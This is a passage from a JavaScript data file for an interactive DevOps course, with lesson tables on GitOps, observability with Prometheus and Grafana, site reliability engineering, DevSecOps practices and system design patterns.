truth", "text": "In GitOps the desired state of your system lives in Git. A controller inside the cluster (Argo CD or Flux) continuously compares the cluster with Git and fixes any difference. Deploying becomes a pull request, history is the audit log and rollback is a git revert.", "idea": "Pull, not push: the cluster pulls its own state from Git.", "scene": {"k": 2}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Desired state in Git", "Manifests, Helm values or Kustomize.", "apps/web/values-prod.yaml", "One place to see what should run."], ["Controller", "Watches Git and the cluster.", "Argo CD Application points at a repo path", "Keeps them equal."], ["Drift", "Someone changed the cluster by hand.", "kubectl edit on a live deployment", "The controller reverts it or alerts."], ["Change = pull request", "Review and approvals before release.", "Bump image tag in a PR", "Audit trail and peer review for free."], ["Rollback", "Revert the commit.", "git revert abc123", "Simple and traceable."], ["Separate repos", "App code and environment config apart.", "app repo builds the image, config repo holds tags", "CI updates the config repo."], ["Secrets", "Never plain text in Git.", "Sealed Secrets, SOPS, External Secrets", "Encrypt or reference a vault."]]}, {"label": "Progressive delivery", "tag": "ADVANCED", "title": "Progressive delivery, versioning and release notes", "text": "Progressive delivery combines canaries, feature flags and automated analysis (for example Argo Rollouts) so traffic increases only while metrics stay healthy. Version releases with semantic versioning and generate notes from commits so everyone knows what changed.", "idea": "Let metrics decide how far a release goes.", "scene": {"k": 3}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Automated analysis", "Query Prometheus during rollout.", "Abort if error rate above 1 percent", "No human needed for a bad canary."], ["Traffic shifting", "Service mesh or ingress weights.", "10, 30, 60, 100 percent", "Fine-grained control."], ["Semantic versioning", "MAJOR breaking, MINOR feature, PATCH fix.", "1.4.2 to 1.5.0", "Consumers know what to expect."], ["Conventional commits", "Structured messages drive notes.", "feat: add login, fix: null user", "Auto-generate changelogs."], ["Git tags", "Mark release points.", "git tag -a v1.5.0 -m \"release\"   git push origin v1.5.0", "Pipeline can build from a tag."], ["Release checklist", "Same steps every time.", "Tests green, migration ready, rollback tested, on-call informed", "Reduces human error."]]}]
});

/* ---------- Observability: Prometheus, Grafana, logs and traces lesson ---------- */
var OBSM=[[["Level", "Intermediate"], ["Pillars", "3"], ["Standard", "OpenTelemetry"], ["Goal", "answer why"]], [["Level", "Intermediate"], ["Model", "pull"], ["Query", "PromQL"], ["Port", "9090"]], [["Level", "Intermediate"], ["Signals", "latency traffic errors saturation"], ["Method", "RED and USE"], ["Risk", "alert fatigue"]], [["Level", "Advanced"], ["Logs", "Loki, ELK"], ["Traces", "Jaeger, Tempo"], ["Standard", "OpenTelemetry"]]];
var OBSN=[[["Metrics", "numbers over time", "clock", "run"], ["Logs", "events", "file", "ok"], ["Traces", "request path", "gear", "ok"], ["Dashboards", "see", "server", "ok"], ["Alerts", "notify", "shield", "ok"], ["Correlation", "link them", "key", "ok"]], [["Targets", "/metrics", "server", "run"], ["Scrape", "every 15s", "clock", "ok"], ["TSDB", "storage", "disk", "ok"], ["PromQL", "query", "gear", "ok"], ["Alertmanager", "route alerts", "shield", "ok"], ["Grafana", "dashboards", "cloud", "ok"]], [["Latency", "how slow", "clock", "run"], ["Traffic", "how much", "cloud", "ok"], ["Errors", "how many fail", "shield", "bad"], ["Saturation", "how full", "server", "ok"], ["Runbook", "what to do", "file", "ok"], ["On-call", "who responds", "key", "ok"]], [["App logs", "JSON", "file", "run"], ["Agent", "Promtail, Fluent Bit", "gear", "ok"], ["Store", "Loki, Elasticsearch", "disk", "ok"], ["Query", "LogQL, Kibana", "server", "ok"], ["OpenTelemetry", "instrument", "key", "ok"], ["Jaeger / Tempo", "trace view", "cloud", "ok"]]];
var OBSC=["Detect, locate, explain", "Scrape, store, query, alert", "Four golden signals", "One pipeline for all signals"];
function OBSMetrics(s){return OBSM[s.k].map(function(r){return [r[0],r[1],'ok']})}
function drawOBS(s){
  IOY=70;var o='',q=Qnew(),k=s.k,N=OBSN[k],xs=[0.4,4.9,9.4],n=N.length,ys=n<=3?[2.6]:[0.2,5.2];
  N.forEach(function(d,i){var r=n<=3?0:(i<3?0:1),c=i%3;o+=fnode(q,n<=3?xs[i]:xs[c],ys[r],d[0],d[3],d[2],d[1])});
  o+=chip(330,30,OBSC[k],null);
  return Qflush(q)+o;
}
LESSONS.push({
  id:'observe',icon:'clock',parts:[["server", {}, "Metric", "A number sampled over time."], ["cloud", {}, "Dashboard", "A shared view of system health."], ["file", {"t": "doc"}, "Trace", "The path of one request across services."], ["shield", {}, "Alert", "A notification when a rule is breached."]],name:'Observability: Prometheus, Grafana, logs and traces',
  blurb:"Metrics, logs and traces, PromQL basics, golden-signal dashboards, alert design, central logging and OpenTelemetry.",
  legend:[["c-req", "current topic"], ["c-res", "related"], ["c-bad", "risk"]],
  draw:drawOBS,metrics:OBSMetrics,
  steps:[{"label": "Three pillars", "tag": "OBSERVE", "title": "Metrics, logs and traces", "text": "Monitoring tells you that something is wrong. Observability lets you ask why. It rests on three kinds of data: metrics (numbers over time), logs (events) and traces (a request followed across services). Use metrics to detect, traces to locate and logs to explain.", "idea": "Detect with metrics, locate with traces, explain with logs.", "scene": {"k": 0}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Metrics", "Numeric samples with labels.", "http_requests_total{status=\"500\"}", "Cheap, good for alerts and trends."], ["Logs", "Timestamped records of events.", "2026-12-01T10:01:02 ERROR payment failed order=42", "Rich detail, costly at scale."], ["Traces", "One request across many services.", "frontend 120ms, cart 40ms, payment 900ms", "Shows which service is slow."], ["Monitoring versus observability", "Known questions versus new ones.", "Dashboard of CPU versus ad hoc query on user id", "You cannot predict every failure."], ["Cardinality", "Too many label values explode cost.", "user_id as a metric label", "Keep high-cardinality data in logs and traces."], ["Correlation IDs", "One ID through all signals.", "trace_id in every log line", "Jump from alert to cause fast."]]}, {"label": "Prometheus", "tag": "METRICS", "title": "Prometheus and PromQL", "text": "Prometheus pulls (scrapes) metrics from your services at an interval and stores them as time series. You query with PromQL. Counters only go up, so you use rate() to see per-second change. Gauges go up and down. Histograms record distributions so you can compute percentiles.", "idea": "Counter plus rate(), gauge as is, histogram for latency percentiles.", "scene": {"k": 1}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Metric types", "Counter, gauge, histogram, summary.", "requests_total (counter), memory_bytes (gauge)", "Choose the right type."], ["rate()", "Per-second rate of a counter.", "rate(http_requests_total[5m])", "Never graph a raw counter."], ["Aggregation", "Combine series.", "sum by (service) (rate(http_requests_total[5m]))", "Group by label."], ["Error ratio", "Share of failures.", "sum(rate(http_requests_total{status=~\"5..\"}[5m])) / sum(rate(http_requests_total[5m]))", "The core reliability signal."], ["Latency percentile", "From histogram buckets.", "histogram_quantile(0.95, sum by (le) (rate(http_request_duration_seconds_bucket[5m])))", "p95 shows what slow users feel."], ["Exporters", "Metrics for things without /metrics.", "node_exporter, blackbox_exporter", "Host and probe metrics."], ["Kubernetes", "Scrape pods by annotations or ServiceMonitor.", "kube-prometheus-stack Helm chart", "A common starting point."]]}, {"label": "Grafana and alerts", "tag": "DASHBOARDS", "title": "Dashboards and good alerting", "text": "Grafana turns data into dashboards. Start with the four golden signals: latency, traffic, errors and saturation. Alert on symptoms users feel, not on every cause, and make each alert actionable with a runbook link. Too many alerts cause alert fatigue and real problems get ignored.", "idea": "Page a human only for something a human must fix now.", "scene": {"k": 2}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Golden signals", "Latency, traffic, errors, saturation.", "p95 latency, requests per second, 5xx rate, CPU and queue depth", "Covers most user-visible issues."], ["RED and USE", "Rate, errors, duration for services. Utilisation, saturation, errors for resources.", "RED for APIs, USE for hosts", "Two simple checklists."], ["Good alert", "Symptom, urgent, actionable.", "Error ratio above 2 percent for 10 minutes", "Waking someone needs a real problem."], ["Alert design", "Thresholds with a duration, severity and routing.", "for: 10m, severity: page", "Reduces flapping."], ["Runbooks", "Steps linked from the alert.", "annotations: runbook_url", "Faster, calmer response."], ["Dashboards as code", "Store JSON or Jsonnet in Git.", "Grafana provisioning, Terraform provider", "Reproducible and reviewed."], ["Alert fatigue", "Too many noisy alerts.", "Review and delete alerts monthly", "Protects the on-call team."]]}, {"label": "Logging and tracing", "tag": "STACK", "title": "Central logging, tracing and OpenTelemetry", "text": "Ship logs from every host and container to one searchable place such as Loki or the ELK stack. Write structured logs (JSON) with a trace ID. OpenTelemetry is the open standard for producing metrics, logs and traces from your code, and tools such as Jaeger or Tempo display the traces.", "idea": "Structured logs plus one trace ID make debugging fast.", "scene": {"k": 3}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Structured logs", "JSON with fields instead of free text.", "{\"level\":\"error\",\"msg\":\"payment failed\",\"order\":42,\"trace_id\":\"ab12\"}", "Searchable and parseable."], ["Log shipping", "An agent forwards logs.", "Fluent Bit, Promtail, Filebeat", "Central place, survives server loss."], ["LogQL example", "Query logs in Loki.", "{app=\"web\"} |= \"error\" | json | order=\"42\"", "Filter by label then text."], ["Retention and cost", "Logs grow fast.", "Keep 14 days hot, archive the rest", "Balance cost and investigation needs."], ["OpenTelemetry", "Vendor-neutral instrumentation.", "OTel SDK and Collector", "Switch backends without changing code."], ["Tracing", "Spans form a trace.", "span: POST /checkout, child: db.query", "Find the slow hop."], ["Sensitive data", "Do not log secrets or personal data.", "Mask tokens and card numbers", "Logs are often widely readable."]]}]
});

/* ---------- Site reliability engineering lesson ---------- */
var SREM=[[["Level", "Intermediate"], ["SLI", "success ratio"], ["SLO", "99.9 percent"], ["Budget", "0.1 percent"]], [["Level", "Advanced"], ["Window", "30 days"], ["Alert", "burn rate"], ["Policy", "freeze when spent"]], [["Level", "Intermediate"], ["Lead", "incident commander"], ["Priority", "restore service"], ["Output", "postmortem"]], [["Level", "Advanced"], ["Format", "blameless"], ["Practice", "game days"], ["Tools", "k6, Chaos Mesh"]]];
var SREN=[[["SLI", "what you measure", "clock", "run"], ["SLO", "target", "shield", "ok"], ["SLA", "contract", "file", "ok"], ["Error budget", "allowed failure", "gear", "ok"], ["Toil", "manual work", "server", "bad"], ["Automation", "remove toil", "key", "ok"]], [["User journey", "login, checkout", "cloud", "run"], ["SLI", "good / total", "clock", "ok"], ["SLO", "99.9 percent", "shield", "ok"], ["Burn rate", "speed of spending", "gear", "ok"], ["Policy", "freeze features", "lock", "ok"], ["Review", "monthly", "file", "ok"]], [["Detect", "alert fires", "shield", "run"], ["Triage", "severity", "gear", "ok"], ["Mitigate", "roll back, fail over", "clock", "ok"], ["Communicate", "status page", "cloud", "ok"], ["Resolve", "service healthy", "server", "ok"], ["Review", "postmortem", "file", "ok"]], [["Timeline", "what happened", "clock", "run"], ["Root cause", "5 whys", "key", "ok"], ["Actions", "owners, dates", "file", "ok"], ["Chaos test", "break on purpose", "shield", "bad"], ["Load test", "find limits", "gear", "ok"], ["Capacity", "plan ahead", "disk", "ok"]]];
var SREC=["SLI measures, SLO targets, budget decides", "Burn-rate alerts protect the budget", "Detect, triage, mitigate, communicate, learn", "Blameless, actionable, tracked"];
function SREMetrics(s){return SREM[s.k].map(function(r){return [r[0],r[1],'ok']})}
function drawSRE(s){
  IOY=70;var o='',q=Qnew(),k=s.k,N=SREN[k],xs=[0.4,4.9,9.4],n=N.length,ys=n<=3?[2.6]:[0.2,5.2];
  N.forEach(function(d,i){var r=n<=3?0:(i<3?0:1),c=i%3;o+=fnode(q,n<=3?xs[i]:xs[c],ys[r],d[0],d[3],d[2],d[1])});
  o+=chip(330,30,SREC[k],null);
  return Qflush(q)+o;
}
LESSONS.push({
  id:'sre',icon:'shield',parts:[["server", {}, "SLO", "The reliability target."], ["cloud", {}, "Error budget", "How much failure is allowed."], ["file", {"t": "doc"}, "Incident", "An event harming users."], ["shield", {}, "Postmortem", "A blameless write-up that drives fixes."]],name:'Site reliability engineering',
  blurb:"SLIs, SLOs and error budgets, burn-rate alerts, incident management, blameless postmortems, load testing and chaos engineering.",
  legend:[["c-req", "current topic"], ["c-res", "related"], ["c-bad", "risk"]],
  draw:drawSRE,metrics:SREMetrics,
  steps:[{"label": "SRE basics", "tag": "RELIABILITY", "title": "Site reliability engineering in plain words", "text": "SRE applies software engineering to operations. Instead of promising 100 percent uptime, which is impossible and very expensive, you agree a target reliability and use the gap as an error budget. While budget remains you ship features. When it is spent you slow down and fix reliability.", "idea": "Reliability is a feature with a price. Pick a target and measure it.", "scene": {"k": 0}, "cols": ["Means", "Example", "Why it matters"], "rows": [["SLI", "A measurable indicator of service quality.", "Share of requests that return 2xx in under 300 ms", "Pick what users feel."], ["SLO", "The target for an SLI over a period.", "99.9 percent over 30 days", "Agreed with the product team."], ["SLA", "A contract with consequences.", "Credits if availability falls under 99.5 percent", "Set looser than the SLO."], ["Error budget", "100 percent minus the SLO.", "99.9 percent leaves about 43 minutes a month", "Balances speed and stability."], ["Toil", "Manual, repetitive work that grows with the service.", "Restarting servers by hand", "Automate it away."], ["What 9s mean", "Allowed downtime per month.", "99 percent about 7 hours, 99.9 about 43 min, 99.99 about 4 min", "Each extra 9 costs far more."]]}, {"label": "Budgets and policy", "tag": "SLO", "title": "Setting SLOs and using error budgets", "text": "Choose few SLIs tied to user journeys, such as availability and latency of login and checkout. Set the SLO from what users need, not what you hit today. Track budget burn, alert when it burns too fast (burn-rate alerts) and agree a policy in advance for what happens when the budget is gone.", "idea": "Alert on burn rate, not on every blip.", "scene": {"k": 1}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Pick SLIs", "Availability and latency of key journeys.", "Checkout success and p95 latency", "Fewer, meaningful indicators."], ["Set the SLO", "Based on user need and cost.", "99.9 percent availability, 95 percent under 400 ms", "Too high wastes money, too low upsets users."], ["Measure", "Good events divided by valid events.", "sum(rate(ok[30d])) / sum(rate(total[30d]))", "Use the load balancer or service metrics."], ["Burn rate", "How fast the budget is used.", "Burn 14.4x over 1 hour pages, 6x over 6 hours pages, 1x over 3 days opens a ticket", "Fast burn needs fast action."], ["Budget policy", "What happens at zero.", "Feature freeze, focus on reliability work", "Agreed in advance."], ["Review", "Check SLOs regularly.", "Monthly reliability review", "Adjust as the product changes."]]}, {"label": "Incidents", "tag": "ON-CALL", "title": "On-call and incident management", "text": "During an incident the goal is to restore service first and find the cause later. Assign roles: an incident commander who coordinates, someone who communicates and responders who fix. Declare severity, keep a timeline, communicate on a schedule and hand over cleanly. Mitigate (roll back, scale, fail over) before you debug.", "idea": "Stop the bleeding first. One commander, clear roles, regular updates.", "scene": {"k": 2}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Severity", "How bad is it.", "SEV1 outage, SEV2 major degradation, SEV3 minor", "Drives who joins and how fast."], ["Roles", "Commander, communications lead, responders, scribe.", "One person decides, others do", "Avoids chaos."], ["Mitigate first", "Make it stop hurting users.", "Roll back, scale up, fail over, disable a feature flag", "Root cause can wait."], ["Communication", "Regular updates to users and leaders.", "Status page every 30 minutes", "Silence causes more escalations."], ["On-call health", "Sustainable rotations.", "Primary and secondary, follow-the-sun, time off after pages", "Burnout hurts reliability."], ["Runbooks", "Pre-written steps for known issues.", "Restart a stuck queue consumer", "Faster and calmer response."]]}, {"label": "Postmortems and resilience", "tag": "LEARN", "title": "Blameless postmortems, capacity and chaos", "text": "After an incident write a blameless postmortem: what happened, impact, timeline, root causes and contributing factors, what went well and action items with owners. The aim is learning, not blame. Then test your resilience on purpose with load tests, failover drills and chaos experiments in a safe way, and plan capacity before you need it.", "idea": "Fix the system, not the person. Track action items to completion.", "scene": {"k": 3}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Postmortem sections", "Summary, impact, timeline, causes, lessons, actions.", "Detected at 10:01, mitigated at 10:19", "Shared widely."], ["Blameless", "Focus on conditions, not individuals.", "\"The deploy tool allowed it\" not \"Sam did it\"", "People report problems honestly."], ["Action items", "Specific, owned, dated.", "Add alert on queue depth, owner A, due Jan 10", "Track until done."], ["Load testing", "Find limits before users do.", "k6 run script.js", "Plan capacity from data."], ["Chaos engineering", "Inject failures safely.", "Kill a pod, add latency, drop a zone", "Start in staging with a small blast radius."], ["Game days", "Practise incidents with the team.", "Simulated outage and a timed response", "Builds muscle memory."], ["Capacity planning", "Forecast growth.", "Add headroom of 30 percent", "Avoid saturation outages."]]}]
});

/* ---------- DevSecOps lesson ---------- */
var DSOM=[[["Level", "Intermediate"], ["Idea", "shift left"], ["Checks", "SAST SCA DAST"], ["Goal", "fast feedback"]], [["Level", "Advanced"], ["SBOM", "Syft, CycloneDX"], ["Sign", "cosign"], ["Framework", "SLSA"]], [["Level", "Intermediate"], ["Store", "Vault, Secrets Manager"], ["Rule", "never in Git"], ["Leak", "revoke first"]], [["Level", "Advanced"], ["Policy", "Kyverno, OPA"], ["Runtime", "Falco"], ["Audit", "CloudTrail, K8s audit"]]];
var DSON=[[["Plan", "threat model", "file", "run"], ["Code", "SAST, secrets", "key", "ok"], ["Build", "SCA, SBOM", "gear", "ok"], ["Test", "DAST", "shield", "ok"], ["Deploy", "IaC scan, sign", "cloud", "ok"], ["Run", "runtime, audit", "clock", "ok"]], [["Pin versions", "lock files", "file", "run"], ["SBOM", "ingredient list", "file", "ok"], ["Sign", "cosign", "key", "ok"], ["Verify", "admission policy", "shield", "ok"], ["Provenance", "SLSA", "cloud", "ok"], ["Update", "Dependabot", "gear", "ok"]], [["Vault", "central store", "lock", "run"], ["IAM role", "no static keys", "key", "ok"], ["Rotate", "change often", "clock", "ok"], ["Scan", "gitleaks", "shield", "ok"], ["Inject", "at runtime", "gear", "ok"], ["Revoke", "if leaked", "file", "bad"]], [["Policy as code", "OPA, Kyverno", "file", "run"], ["Least privilege", "minimal IAM", "lock", "ok"], ["NetworkPolicy", "pod firewall", "shield", "ok"], ["Pod security", "no root", "gear", "ok"], ["Falco", "runtime alerts", "clock", "ok"], ["Audit logs", "who did what", "file", "ok"]]];
var DSOC=["Security at every stage", "SBOM, signatures, provenance", "Short-lived, central, rotated", "Guardrails plus runtime detection"];
function DSOMetrics(s){return DSOM[s.k].map(function(r){return [r[0],r[1],'ok']})}
function drawDSO(s){
  IOY=70;var o='',q=Qnew(),k=s.k,N=DSON[k],xs=[0.4,4.9,9.4],n=N.length,ys=n<=3?[2.6]:[0.2,5.2];
  N.forEach(function(d,i){var r=n<=3?0:(i<3?0:1),c=i%3;o+=fnode(q,n<=3?xs[i]:xs[c],ys[r],d[0],d[3],d[2],d[1])});
  o+=chip(330,30,DSOC[k],null);
  return Qflush(q)+o;
}
LESSONS.push({
  id:'devsecops',icon:'lock',parts:[["server", {}, "Pipeline", "Where automated checks run."], ["cloud", {}, "Scanner", "SAST, SCA, DAST and secret detection."], ["file", {"t": "doc"}, "SBOM", "List of every component in the software."], ["shield", {}, "Policy", "Rules enforced as code."]],name:'DevSecOps',
  blurb:"Security in the pipeline: threat modelling, SAST, SCA, DAST, secrets management, SBOMs, signing, policy as code and runtime detection.",
  legend:[["c-req", "current topic"], ["c-res", "related"], ["c-bad", "risk"]],
  draw:drawDSO,metrics:DSOMetrics,
  steps:[{"label": "Shift left", "tag": "DSOSECOPS", "title": "Security inside the pipeline", "text": "DevSecOps builds security into every stage instead of checking at the end. Shift left means finding problems early, when they are cheap to fix. Automate scans in the pipeline, keep secrets out of code, patch dependencies and give developers fast, clear feedback.", "idea": "Every pull request gets automatic security checks, with results developers can act on.", "scene": {"k": 0}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Threat modelling", "Think like an attacker during design.", "What can go wrong with login? (STRIDE)", "Cheapest time to fix."], ["Secrets scanning", "Find keys in code and history.", "gitleaks git, GitHub secret scanning", "Leaked keys are used within minutes."], ["SAST", "Static analysis of source.", "Semgrep, CodeQL, SonarQube", "Finds injection and unsafe patterns."], ["SCA", "Scan dependencies for known flaws.", "npm audit, pip-audit, Dependabot, Trivy fs", "Most code is third-party."], ["DAST", "Test the running app.", "OWASP ZAP baseline scan", "Finds runtime and config issues."], ["Container and IaC scans", "Check images and templates.", "trivy image, trivy config, checkov", "Catch open buckets and root containers."]]}, {"label": "Supply chain", "tag": "TRUST", "title": "Dependencies, SBOMs and signed artifacts", "text": "Attackers target what you depend on. Pin and update dependencies, generate a software bill of materials (SBOM) listing every component, build in a clean CI environment and sign images so the cluster runs only what your pipeline produced. Use minimal base images and verify what you pull.", "idea": "Know what is in your software and prove where it came from.", "scene": {"k": 1}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Lock files", "Exact dependency versions.", "package-lock.json, poetry.lock", "Repeatable builds."], ["Automated updates", "Pull requests for new versions.", "Dependabot, Renovate", "Patch quickly with tests."], ["SBOM", "A list of every component and version.", "syft myapp:1.4.2 -o cyclonedx-json", "Answer \"are we affected?\" in minutes."], ["Image signing", "Prove who built an image.", "cosign sign registry/myapp:1.4.2", "Cluster can refuse unsigned images."], ["Admission control", "Policies at deploy time.", "Kyverno or OPA Gatekeeper: no root, no latest, signed only", "Enforces standards automatically."], ["Typosquatting", "Malicious packages with similar names.", "reqeusts instead of requests", "Review new dependencies."], ["Provenance", "Evidence of how an artifact was built.", "SLSA levels, GitHub attestations", "Detect tampering."]]}, {"label": "Secrets", "tag": "SECRETS", "title": "Managing secrets safely", "text": "Secrets are passwords, tokens, keys and certificates. Never commit them, never bake them into images and never pass them as visible command arguments. Use a secret manager (Vault, AWS Secrets Manager), give workloads short-lived credentials through identity, rotate regularly and revoke anything exposed immediately.", "idea": "If a secret ever touched Git, treat it as stolen: revoke and rotate.", "scene": {"k": 2}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Where not to put them", "Code, images, chat, shell history.", "API_KEY=abc in a Dockerfile", "They are copied everywhere."], ["Environment and files", "Inject at runtime.", "Kubernetes Secret, mounted file, env from a vault agent", "Keeps secrets out of images."], ["Secret managers", "Central, audited, access controlled.", "HashiCorp Vault, AWS Secrets Manager, Azure Key Vault", "One place to rotate and audit."], ["Workload identity", "Use roles instead of keys.", "IAM role for service account, GitHub OIDC", "Nothing static to steal."], ["Rotation", "Replace regularly and after staff changes.", "Rotate database passwords every 30 days", "Limits the damage window."], ["Masked prompts", "Do not type secrets as visible arguments.", "read -s TOKEN rather than --token abc", "Arguments show in ps and history."], ["If leaked", "Revoke first, clean later.", "Disable the key, rotate, check access logs, then remove from history", "Removing from Git alone is not enough."]]}, {"label": "Policy and runtime", "tag": "ENFORCE", "title": "Policy as code, least privilege and runtime security", "text": "Write security rules as code so they run automatically: Terraform checks, Kubernetes admission policies, network policies. Give every service only the permissions it needs. At runtime, watch for suspicious behaviour with tools such as Falco, keep audit logs and practise detection and response, as in the incident lessons.", "idea": "Automate the guardrails and watch what runs.", "scene": {"k": 3}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Policy as code", "Rules checked automatically.", "Deny containers running as root, deny public buckets", "Consistent and reviewable."], ["IaC scanning", "Check Terraform before apply.", "trivy config . or checkov -d .", "Catches misconfigurations early."], ["Least privilege", "Minimum permissions.", "IAM policy allows only s3:GetObject on one bucket", "Limits what a compromise can do."], ["Kubernetes hardening", "Restrict pods.", "runAsNonRoot, readOnlyRootFilesystem, drop capabilities, NetworkPolicy default deny", "Blocks common escapes."], ["Runtime detection", "Alert on odd behaviour.", "Falco: shell opened in a container", "Finds what scans cannot."], ["Audit logging", "Record API activity.", "CloudTrail, Kubernetes audit log", "Needed for investigations."], ["Compliance as code", "Continuous checks against a benchmark.", "CIS Benchmarks, kube-bench", "Evidence for auditors."]]}]
});

/* ---------- Architecture and system design for DevOps lesson ---------- */
var ARCM=[[["Level", "Intermediate"], ["Trade-off", "agility vs complexity"], ["Rule", "own your data"], ["Entry", "API gateway"]], [["Level", "Intermediate"], ["Factors", "12"], ["Config", "env vars"], ["Logs", "stdout"]], [["Level", "Intermediate"], ["ACID", "relational"], ["Cache", "Redis"], ["Queue", "at least once"]], [["Level", "Advanced"], ["Retry", "exponential backoff"], ["Breaker", "open, half-open, closed"], ["Serverless", "cold starts"]]];
var ARCN=[[["Monolith", "one app", "server", "run"], ["Modular monolith", "clear modules", "gear", "ok"], ["Service", "owns its data", "cloud", "ok"], ["API gateway", "one entry", "shield", "ok"], ["Network", "can fail", "clock", "bad"], ["Observability", "essential", "file", "ok"]], [["Codebase", "one repo", "file", "run"], ["Config", "environment", "key", "ok"], ["Stateless", "no local state", "server", "ok"], ["Backing services", "attach by URL", "cloud", "ok"], ["Logs", "to stdout", "file", "ok"], ["Disposable", "fast start/stop", "clock", "ok"]], [["SQL", "PostgreSQL", "disk", "run"], ["NoSQL", "DynamoDB, Mongo", "disk", "ok"], ["Cache", "Redis", "gear", "ok"], ["Queue", "SQS, RabbitMQ", "cloud", "ok"], ["Stream", "Kafka", "cloud", "ok"], ["Idempotency", "safe retries", "key", "ok"]], [["Timeout", "never wait forever", "clock", "run"], ["Retry + backoff", "with jitter", "gear", "ok"], ["Circuit breaker", "stop calling", "shield", "ok"], ["Bulkhead", "isolate", "lock", "ok"], ["Fallback", "degrade", "file", "ok"], ["Serverless", "Lambda", "cloud", "ok"]]];
var ARCC=["Start simple, split on real pain", "Stateless, configurable, disposable", "Pick storage by access pattern", "Assume dependencies fail"];
function ARCMetrics(s){return ARCM[s.k].map(function(r){return [r[0],r[1],'ok']})}
function drawARC(s){
  IOY=70;var o='',q=Qnew(),k=s.k,N=ARCN[k],xs=[0.4,4.9,9.4],n=N.length,ys=n<=3?[2.6]:[0.2,5.2];
  N.forEach(function(d,i){var r=n<=3?0:(i<3?0:1),c=i%3;o+=fnode(q,n<=3?xs[i]:xs[c],ys[r],d[0],d[3],d[2],d[1])});
  o+=chip(330,30,ARCC[k],null);
  return Qflush(q)+o;
}
LESSONS.push({
  id:'arch',icon:'cloud',parts:[["server", {}, "Service", "A deployable unit that owns its data."], ["cloud", {}, "Queue", "Buffers work between services."], ["file", {"t": "doc"}, "Cache", "Fast memory store for hot data."], ["shield", {}, "Breaker", "Stops calls to a failing dependency."]],name:'Architecture and system design for DevOps',
  blurb:"Monolith versus microservices, twelve-factor apps, databases, caches and queues, resilience patterns and serverless.",
  legend:[["c-req", "current topic"], ["c-res", "related"], ["c-bad", "risk"]],
  draw:drawARC,metrics:ARCMetrics,
  steps:[{"label": "Monolith to microservices", "tag": "DESIGN", "title": "Monoliths, microservices and when to split", "text": "A monolith is one deployable application. Microservices split it into small services that own their data and talk over the network. Microservices let teams ship independently and scale parts separately, but add network failures, many deployments and complex debugging. Start simple and split when the pain is real.", "idea": "Do not start with microservices. Split along business boundaries when a team or scaling need demands it.", "scene": {"k": 0}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Monolith", "Everything in one process and database.", "Rails or Django app", "Simple to build, test and deploy at first."], ["Microservices", "Small services with their own data.", "orders, payments, users", "Independent teams and scaling."], ["Costs", "Network calls fail, data is spread out, operations grow.", "Distributed transactions, many pipelines", "Only pay it when worth it."], ["Boundaries", "Split by business capability.", "Domain-driven design contexts", "Wrong boundaries cause chatty services."], ["API gateway", "One front door.", "Routing, auth, rate limiting", "Hides internal structure."], ["Service discovery", "Find services by name.", "Kubernetes DNS: payments.default.svc", "No hard-coded addresses."]]}, {"label": "12-factor", "tag": "PRINCIPLES", "title": "The twelve-factor app", "text": "The twelve-factor methodology describes cloud-friendly apps. The key ideas: one codebase, explicit dependencies, config in the environment, backing services as attached resources, stateless processes, logs as streams and disposable processes that start fast and shut down cleanly.", "idea": "Stateless, configurable and disposable apps are easy to scale and to run in containers.", "scene": {"k": 1}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Codebase and dependencies", "One repo, declared dependencies.", "package.json, requirements.txt", "Repeatable builds."], ["Config", "Settings in the environment.", "DATABASE_URL, not a hard-coded host", "Same build, any environment."], ["Backing services", "Databases and queues are replaceable resources.", "Swap a local DB for a managed one by changing a URL", "Loose coupling."], ["Stateless processes", "Keep state in a database or cache, not memory or local disk.", "Session in Redis", "Any instance can serve any request."], ["Port binding and concurrency", "Expose a port, scale by adding processes.", "Run more containers", "Horizontal scaling."], ["Disposability", "Start fast, stop gracefully.", "Handle SIGTERM, finish requests", "Enables autoscaling and rolling updates."], ["Logs as streams", "Write to stdout, let the platform collect.", "console.log JSON", "No log files to manage."]]}, {"label": "Data and messaging", "tag": "DATA", "title": "Databases, caches, queues and events", "text": "Choose storage by access pattern. Relational databases suit related data and transactions, key-value and document stores suit simple lookups at scale, caches speed up reads. Queues and event streams decouple services: a producer sends a message and a consumer processes it later, so spikes are absorbed and failures can be retried.", "idea": "Decouple with queues. Make consumers idempotent because messages can arrive twice.", "scene": {"k": 2}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Relational", "Tables, joins, transactions.", "PostgreSQL, MySQL", "Strong consistency for orders and money."], ["NoSQL", "Key-value or document at scale.", "DynamoDB, MongoDB", "Simple access patterns, easy to scale."], ["Cache", "Memory store for hot data.", "Redis: GET product:42", "Less load and faster responses. Plan for invalidation."], ["Queue", "Buffer work between services.", "SQS, RabbitMQ", "Absorbs spikes, enables retries."], ["Event stream", "Ordered log of events.", "Kafka, Kinesis", "Many consumers replay history."], ["Delivery guarantees", "At most once, at least once, exactly once (hard).", "Design consumers to be idempotent", "Duplicates will happen."], ["Backups", "Restore tests matter more than backup jobs.", "Daily snapshot, point-in-time recovery, test restore monthly", "A backup you never restored is a hope."]]}, {"label": "Resilience patterns", "tag": "RESILIENCE", "title": "Timeouts, retries, circuit breakers and serverless", "text": "In a distributed system something is always failing. Set timeouts on every call, retry with exponential backoff and jitter, stop calling a failing service with a circuit breaker, limit concurrent work with bulkheads and degrade gracefully. Serverless functions remove server management and scale to zero, but have cold starts, time limits and vendor ties.", "idea": "Assume dependencies fail. Time out, retry carefully, break the circuit and degrade.", "scene": {"k": 3}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Timeouts", "Every network call gets a limit.", "HTTP client timeout 2 s", "No timeout means stuck threads."], ["Retries", "Try again, but carefully.", "Backoff 1 s, 2 s, 4 s plus random jitter", "Retry storms make outages worse."], ["Circuit breaker", "Stop calling a 